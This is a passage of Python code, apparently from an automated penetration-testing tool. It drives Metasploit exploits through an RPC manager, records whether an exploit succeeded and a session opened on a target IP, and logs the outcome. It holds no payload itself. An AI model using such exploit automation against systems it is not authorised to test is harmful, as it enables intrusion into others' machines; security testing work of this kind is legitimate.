                # Enhance the parsed result with information from the action
                enhanced_result = {
                    "exploit_successful": parsed_result.get("exploit_successful", parsed_result.get("scan_successful", success)),
                    "service_exploited": exploit_action.service,
                    "access_gained": exploit_action.access,
                    "session_opened": parsed_result.get("session_opened", False),
                    "session_id": parsed_result.get("session_id"),
                    "target_os": exploit_action.os if exploit_action.os else "any",
                    "message": f"Exploit targeting {exploit_action.service} on {target_ip} via MsfRpcManager"
                }
                
                # Log the result in detail
                if enhanced_result["exploit_successful"]:
                    self.logger.info(f"Exploit SUCCEEDED: {exploit_action.name} on {target_ip} -> Service: {exploit_action.service}, Access: {exploit_action.access}")
                    if enhanced_result["session_id"]:
                        self.logger.info(f"  - Session created: {enhanced_result['session_id']}")
                else:
                    self.logger.warning(f"Exploit may have FAILED: {exploit_action.name} on {target_ip}")
                
                return True, "Exploit via MsfRpcManager executed successfully", {
                    "stdout": response, "stderr": "", "return_code": 0, "parsed_data": enhanced_result
                }
            else:
                self.logger.error(f"Exploit failed via MsfRpcManager on {target_ip}")
                return False, "Exploit via MsfRpcManager failed", {
                    "stdout": response, "stderr": "", "return_code": 1, "parsed_data": parsed_result
                }
                
        except Exception as e:
            error_msg = f"Exploit error with MsfRpcManager for {target_ip}: {str(e)}"
            self.logger.error(error_msg)
            return False, error_msg, {"parsed_data": {"error": error_msg}}
    